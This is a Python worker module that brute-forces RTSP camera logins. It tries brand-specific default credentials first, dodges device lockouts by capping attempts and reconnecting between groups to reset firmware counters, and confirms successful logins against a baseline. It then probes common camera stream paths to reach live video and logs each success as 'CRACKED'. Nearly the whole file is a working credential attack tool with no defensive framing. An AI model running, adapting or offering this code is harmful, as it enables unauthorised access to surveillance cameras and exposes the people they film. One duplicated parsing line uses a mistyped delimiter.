"""
workers/passfuzz.py — RTSP credential fuzzing worker.
Receives 401 targets (ip, port, paths_401) and tries credentials from creds.txt.
Integrates the full Digest/Basic auth engine with baseline verification.
"""

import asyncio
import base64
import hashlib
import os
import re
from datetime import datetime, timezone

from config import cfg
from workers.logger import log
from workers.brand  import LOCKOUT_BRANDS, BRAND_CREDS, BRAND_PATHS, paths_for_brand

CONNECT_TIMEOUT = cfg.PASSFUZZ_CONNECT_TIMEOUT
REPLY_TIMEOUT   = cfg.PASSFUZZ_REPLY_TIMEOUT
MAX_REPLY_BYTES = cfg.PASSFUZZ_MAX_REPLY_BYTES
BASELINE_USER   = cfg.PASSFUZZ_BASELINE_USER
BASELINE_PASS   = cfg.PASSFUZZ_BASELINE_PASS
MAX_PATHS       = cfg.PASSFUZZ_MAX_PATHS

W = "PASSFUZZ"

# ── auth helpers ──────────────────────────────────────────────────────────────
def _md5(s: str) -> str:
    try:
        return hashlib.md5(s.encode(), usedforsecurity=False).hexdigest()
    except TypeError:
        return hashlib.md5(s.encode()).hexdigest()


_PARAM_RE = re.compile(r'([\w-]+)\s*=\s*(?:"([^"]*)"|([^\s,]+))')


def _parse_challenge(header: str) -> tuple[str, dict]:
    scheme, _, rest = header.partition(" ")
    params: dict[str, str] = {}
    for m in _PARAM_RE.finditer(rest):
        params[m.group(1).lower()] = m.group(2) if m.group(2) is not None else m.group(3)
    return scheme.strip().lower(), params


def _pick_challenge(headers: dict) -> tuple[str, dict] | None:
    found = []
    for h in headers.get("www-authenticate", []):
        for part in re.split(r",\s*(?=Basic |Digest |Bearer )", h):
            s, p = _parse_challenge(part)
            if s in ("basic", "digest"):
                found.append((s, p))
    for s, p in found:
        if s == "digest":
            return s, p
    return found[0] if found else None


def _build_auth(scheme: str, params: dict, user: str, password: str,
                method: str, uri: str) -> str:
    if scheme == "basic":
        return "Basic " + base64.b64encode(f"{user}:{password}".encode()).decode()

    realm  = params.get("realm", "")
    nonce  = params.get("nonce", "")
    opaque = params.get("opaque")
    qop    = params.get("qop", "")
    algo   = params.get("algorithm", "MD5")
    ha1    = _md5(f"{user}:{realm}:{password}")
    ha2    = _md5(f"{method}:{uri}")

    if "auth" in qop:
        nc, cnonce = "00000001", _md5(os.urandom(8).hex())
        resp   = _md5(f"{ha1}:{nonce}:{nc}:{cnonce}:auth:{ha2}")
        parts  = [
            f'username="{user}"', f'realm="{realm}"', f'nonce="{nonce}"',
            f'uri="{uri}"', f'response="{resp}"', "qop=auth",
            f"nc={nc}", f'cnonce="{cnonce}"', f"algorithm={algo}",
        ]
    else:
        resp  = _md5(f"{ha1}:{nonce}:{ha2}")
        parts = [
            f'username="{user}"', f'realm="{realm}"', f'nonce="{nonce}"',
            f'uri="{uri}"', f'response="{resp}"', f"algorithm={algo}",
        ]
    if opaque:
        parts.append(f'opaque="{opaque}"')
    return "Digest " + ", ".join(parts)


_VIDEO_CODECS = ("H264", "H265", "H26", "MPEG4", "MP4V", "JPEG", "MJPEG", "HEVC", "AVC")


def _parse_sdp(body: str) -> dict:
    """Return structured SDP media info from a DESCRIBE response body."""
    has_video = "m=video" in body and (
        "a=rtpmap" in body or any(c in body for c in _VIDEO_CODECS)
    )
    has_audio = "m=audio" in body
    has_meta  = "m=application" in body
    parts     = (["video"] if has_video else []) + (["audio"] if has_audio else []) + (["meta"] if has_meta else [])
    return {
        "has_video":  has_video,
        "has_audio":  has_audio,
        "has_meta":   has_meta,
        "media_type": "+".join(parts) if parts else ("sdp" if "v=0" in body else ""),
        "valid":      has_video or has_audio,
    }


# ── persistent RTSP connection ────────────────────────────────────────────────
class _Conn:
    def __init__(self, ip: str, port: int):
        self.ip = ip; self.port = port
        self.r = self.w = None
        self.reconnects = 0
        self._cseq = 0

    async def _open(self):
        self.r, self.w = await asyncio.wait_for(
            asyncio.open_connection(self.ip, self.port), timeout=CONNECT_TIMEOUT
        )
        self._cseq = 0

    async def close(self):
        if self.w:
            try: self.w.close(); await self.w.wait_closed()
            except Exception: pass
        self.r = self.w = None

    async def _read_reply(self):
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = await asyncio.wait_for(self.r.read(8192), timeout=REPLY_TIMEOUT)
            if not chunk: return None
            buf += chunk
            if len(buf) > MAX_REPLY_BYTES: break
        if b"\r\n\r\n" not in buf: return None

        head, _, body = buf.partition(b"\r\n\r\b")
        head, _, body = buf.partition(b"\r\n\r\n")
        m    = re.search(rb"(?im)^content-length:\s*(\d+)", head)
        clen = int(m.group(1)) if m else 0
        while len(body) < clen:
            chunk = await asyncio.wait_for(self.r.read(8192), timeout=REPLY_TIMEOUT)
            if not chunk: break
            body += chunk

        lines = head.decode("utf-8", errors="replace").split("\r\n")
        code  = None
        if lines and lines[0].startswith("RTSP/"):
            parts = lines[0].split(None, 2)
            if len(parts) >= 2: code = parts[1]
        hdrs: dict[str, list[str]] = {}
        for ln in lines[1:]:
            if not ln: continue
            k, _, v = ln.partition(":")
            hdrs.setdefault(k.strip().lower(), []).append(v.strip())
        return code, hdrs, body.decode("utf-8", errors="replace")

    async def request(self, method: str, uri: str, auth: str | None = None):
        for attempt in range(2):
            if self.w is None or self.w.is_closing():
                await self.close()
                try: await self._open()
                except asyncio.TimeoutError: return "TIMEOUT", {}, ""
                except OSError: return "ERROR", {}, ""

            self._cseq += 1
            req = (f"{method} {uri} RTSP/1.0\r\n"
                   f"CSeq: {self._cseq}\r\n"
                   f"User-Agent: RaptorPassFuzz/2.0\r\n"
                   f"Accept: application/sdp\r\n")
            if auth:
                req += f"Authorization: {auth}\r\n"
            req += "\r\n"
            try:
                self.w.write(req.encode())
                await asyncio.wait_for(self.w.drain(), 1.0)
                msg = await self._read_reply()
            except (asyncio.TimeoutError, OSError, ConnectionResetError):
                msg = None
                await self.close()
                self.reconnects += 1
            if msg is not None:
                return msg
            await self.close()
            self.reconnects += 1
            if attempt == 1:
                return "EMPTY", {}, ""
        return "EMPTY", {}, ""


# ── credential fuzzer ─────────────────────────────────────────────────────────
def _build_cred_plan(
    brand: str,
    full_creds: list[tuple[str, str]],
) -> tuple[list[tuple[str, str]], int, bool]:
    """
    Return (ordered_creds, group_size, ip_locked).
    - ordered_creds : brand-specific first, then remaining generic creds
    - group_size    : max attempts per TCP session before reconnect
    - ip_locked     : if True, ONLY test brand creds (never the full list)
    """
    lockout = LOCKOUT_BRANDS.get(brand)
    brand_first = BRAND_CREDS.get(brand, [])
    seen = {(u, p) for u, p in brand_first}
    generic_rest = [(u, p) for u, p in full_creds if (u, p) not in seen]

    if lockout:
        max_per_session, ip_locked = lockout
        if ip_locked:
            # IP-locked: never try more than the brand list to avoid 30-min lockout
            return brand_first, max_per_session, True
        else:
            # Session-locked: brand first, then generic in groups with reconnects
            return brand_first + generic_rest, max_per_session, False
    else:
        return brand_first + generic_rest, len(full_creds) + 1, False


async def fuzz_creds(ip: str, port: int,
                     paths_401: list[str],
                     creds: list[tuple[str, str]],
                     brand_hint: str = "—",
                     stop_at_first: bool = True) -> dict:
    """
    Try credentials against the first valid 401 path.
    Brand-specific credentials are tried first.  For lockout-prone brands,
    the credential list is capped or grouped with reconnects between groups.

    Returns:
      status         : 'cracked' | 'no_creds' | 'no_challenge' | 'dead'
      working_creds  : list of {user, password, confirm, paths_200}
      scheme         : 'digest' | 'basic' | None
    """
    if not paths_401:
        log(W, "WARN", f"{ip}:{port}  no 401 paths provided")
        return _result(ip, port, "no_challenge", [], None)

    probe_paths              = paths_401[:MAX_PATHS]
    ordered, group_sz, ip_lk = _build_cred_plan(brand_hint, creds)
    conn                     = _Conn(ip, port)

    if ip_lk:
        log(W, "INFO", f"{ip}:{port}  brand={brand_hint} IP-lockout: "
                       f"testing {len(ordered)} brand creds only")
    elif brand_hint != "—":
        log(W, "INFO", f"{ip}:{port}  brand={brand_hint} session-lockout: "
                       f"group_sz={group_sz}  total={len(ordered)}")

    try:
        # ── 1. get a valid challenge ──────────────────────────────────────────
        scheme = params = auth_path = None
        for path in probe_paths:
            uri       = f"rtsp://{ip}:{port}{path}"
            code, hdrs, body = await conn.request("DESCRIBE", uri)
            if code in ("TIMEOUT", "ERROR", "EMPTY"):
                await conn.close(); continue
            if code == "200":
                log(W, "INFO", f"{ip}:{port}  PATH={path!r} now open (no auth)")
                return _result(ip, port, "open", [], None)
            if code == "401":
                ch = _pick_challenge(hdrs)
                if ch:
                    scheme, params, auth_path = ch[0], ch[1], path
                    break

        if not scheme:
            log(W, "WARN", f"{ip}:{port}  no Digest/Basic challenge on any path")
            return _result(ip, port, "no_challenge", [], None)

        log(W, "INFO", f"{ip}:{port}  challenge={scheme.upper()}  "
                       f"path={auth_path!r}  trying {len(ordered)} creds")

        uri = f"rtsp://{ip}:{port}{auth_path}"

        # ── 2. baseline (known wrong credential) ─────────────────────────────
        hdr_base = _build_auth(scheme, params, BASELINE_USER, BASELINE_PASS,
                               "DESCRIBE", uri)
        base_code, base_hdrs, _ = await conn.request("DESCRIBE", uri, hdr_base)
        if base_code in ("TIMEOUT", "ERROR", "EMPTY"):
            log(W, "DEAD", f"{ip}:{port}  dead during baseline")
            return _result(ip, port, "dead", [], scheme)

        if base_code == "401":
            ch = _pick_challenge(base_hdrs)
            if ch: scheme, params = ch

        log(W, "DEBUG", f"{ip}:{port}  baseline_code={base_code}")

        # ── 3. try credentials ────────────────────────────────────────────────
        working:    list[dict] = []
        reconnects: int        = 0
        session_n:  int        = 0   # attempts in current session

        for idx, (user, pwd) in enumerate(ordered, 1):

            # Session-locked brand: reconnect between groups to reset firmware counter
            if not ip_lk and session_n >= group_sz:
                await conn.close()
                reconnects += 1
                session_n   = 0
                log(W, "DEBUG", f"{ip}:{port}  reconnect #{reconnects} (group boundary)")
                # Re-establish challenge after reconnect
                code2, hdrs2, _ = await conn.request("DESCRIBE", uri)
                if code2 == "401":
                    ch2 = _pick_challenge(hdrs2)
                    if ch2: scheme, params = ch2

            hdr = _build_auth(scheme, params, user, pwd, "DESCRIBE", uri)
            code, hdrs, body = await conn.request("DESCRIBE", uri, hdr)
            session_n += 1

            if code in ("TIMEOUT", "ERROR", "EMPTY"):
                if reconnects < 2:
                    # Reconnect and retry this same credential once
                    await conn.close()
                    reconnects += 1
                    session_n   = 0
                    log(W, "WARN", f"{ip}:{port}  {user}:{pwd} → {code}, "
                                   f"reconnecting (attempt {reconnects})")
                    code2, hdrs2, _ = await conn.request("DESCRIBE", uri)
                    if code2 == "401":
                        ch2 = _pick_challenge(hdrs2)
                        if ch2: scheme, params = ch2
                    hdr2 = _build_auth(scheme, params, user, pwd, "DESCRIBE", uri)
                    code, hdrs, body = await conn.request("DESCRIBE", uri, hdr2)
                    session_n += 1
                    if code in ("TIMEOUT", "ERROR", "EMPTY"):
                        log(W, "WARN", f"{ip}:{port}  still dead after reconnect, stopping")
                        break
                else:
                    log(W, "WARN", f"{ip}:{port}  {user}:{pwd} → {code}, "
                                   f"max reconnects reached, stopping")
                    break

            # nonce refresh on 401
            if code == "401":
                ch = _pick_challenge(hdrs)
                if ch: scheme, params = ch
                continue

            # same as baseline → noise
            if code == base_code:
                continue

            # ── confirm: interleave baseline, then retry credential ───────────
            hdr_b = _build_auth(scheme, params, BASELINE_USER, BASELINE_PASS,
                                "DESCRIBE", uri)
            bc, bh, _ = await conn.request("DESCRIBE", uri, hdr_b)
            if bc == "401":
                ch = _pick_challenge(bh)
                if ch: scheme, params = ch
            if bc == code:
                log(W, "DEBUG", f"{ip}:{port}  {user}:{pwd}  noise (baseline={bc})")
                continue

            hdr2 = _build_auth(scheme, params, user, pwd, "DESCRIBE", uri)
            c2, _, b2 = await conn.request("DESCRIBE", uri, hdr2)
            if c2 != code:
                log(W, "DEBUG", f"{ip}:{port}  {user}:{pwd}  not reproducible")
                continue

            # ── confirmed hit ─────────────────────────────────────────────────
            sdp2       = _parse_sdp(b2)
            confirm    = "SDP" if sdp2["valid"] else ("200" if c2 == "200" else "auth-ok")
            media_type = sdp2["media_type"]
            paths_ok   = [auth_path] if c2 == "200" else []

            # auth-ok: probe brand-ordered paths to find the actual stream
            if confirm == "auth-ok":
                brand_sdp_paths = BRAND_PATHS.get(brand_hint, []) or [
                    "/live/main", "/live/0", "/stream1", "/stream",
                    "/Streaming/Channels/101", "/cam/realmonitor?channel=1&subtype=0",
                    "/h264/ch1/main/av_stream", "/ch00/0", "/0", "/video0",
                ]
                for sp in brand_sdp_paths:
                    sp_uri = f"rtsp://{ip}:{port}{sp}"
                    hdr_sp = _build_auth(scheme, params, user, pwd, "DESCRIBE", sp_uri)
                    sc, _, sb = await conn.request("DESCRIBE", sp_uri, hdr_sp)
                    if sc == "200":
                        sdp_sp     = _parse_sdp(sb)
                        paths_ok   = [sp]
                        if sdp_sp["valid"]:
                            confirm    = "SDP"
                            media_type = sdp_sp["media_type"]
                        break

            working.append({
                "user": user, "password": pwd,
                "confirm": confirm, "paths_200": paths_ok,
                "media_type": media_type,
                "cred_position": idx,
            })
            log(W, "HIT",
                f"★ CRACKED  {ip}:{port}  {user}:{pwd}  "
                f"[{scheme}/{confirm}]  paths={paths_ok}")

            if stop_at_first:
                break

        status = "cracked" if working else "no_creds"
        if not working:
            log(W, "INFO", f"{ip}:{port}  no_creds  ({len(ordered)} tried)")

        return _result(ip, port, status, working, scheme)

    finally:
        await conn.close()


def _result(ip, port, status, working_creds, scheme) -> dict:
    return {
        "ip": ip, "port": port, "status": status,
        "working_creds": working_creds, "scheme": scheme,
        "ts": datetime.now(timezone.utc).isoformat(),
    }


# ── credential loader ─────────────────────────────────────────────────────────
def load_creds(path: str) -> list[tuple[str, str]]:
    creds: list[tuple[str, str]] = []
    with open(path, encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            user, _, pwd = line.partition(":")
            if user:
                creds.append((user, pwd))
    seen: set = set()
    return [c for c in creds if c not in seen and not seen.add(c)]
